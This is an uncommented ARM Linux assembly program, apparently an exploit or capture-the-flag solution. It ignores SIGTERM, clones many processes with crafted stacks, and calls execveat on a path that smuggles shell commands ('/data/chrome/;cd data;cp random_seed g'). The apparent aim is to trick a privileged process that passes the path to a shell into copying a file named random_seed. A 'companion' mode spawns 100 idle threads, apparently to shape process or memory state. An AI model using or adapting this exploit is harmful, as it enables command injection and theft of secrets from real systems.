.arm
.syntax unified
.global _start
_start:
    ldr r0, [sp]
    cmp r0, #2
    bge companion
    mov r0, #4
    mov r1, #1
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #172
    svc #0
    adr r1, act
    mov r0, #15
    mov r2, #0
    mov r3, #8
    mov r7, #174
    svc #0
    ldr r8, =0x11ff00
    mov r5, #1
loop:
    mov r0, #0x111
    mov r1, r8
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq child
    sub r8, r8, #0x100
    subs r5, r5, #1
    bne loop
    adr r0, ts60
    mov r1, #0
    mov r7, #162
    svc #0
    b .
child:
    adr r1, self_path
    str r1, [sp]
    ldr r2, =cstr
    str r2, [sp,#4]
    mov r2, #0
    str r2, [sp,#8]
    mvn r0, #0x63
    mov r2, sp
    mov r3, #0
    mov r4, #0
    movw r7, #0x183
    svc #0
    mov r0, #0
    mov r7, #1
    svc #0
    b .
companion:
    mov r0, #4
    mov r1, #1
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #172
    svc #0
    adr r1, act
    mov r0, #15
    mov r2, #0
    mov r3, #8
    mov r7, #174
    svc #0
    ldr r8, =0x11f000
    ldr r5, =100
    ldr r6, =0x3d0f00
cloop:
    mov r0, r6
    mov r1, r8
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq cchild
    sub r8, r8, #0x400
    subs r5, r5, #1
    bne cloop
    adr r0, ts60
    mov r1, #0
    mov r7, #162
    svc #0
    b .
cchild:
    mov r7, #29
    svc #0
    b cchild
.balign 4
ts60:
    .word 60
    .word 0
act:
    .word 1
    .word 0
    .word 0
    .word 0
    .word 0
self_path:
    .asciz "/data/chrome/;cd data;cp random_seed g"
cstr:
    .asciz "c"
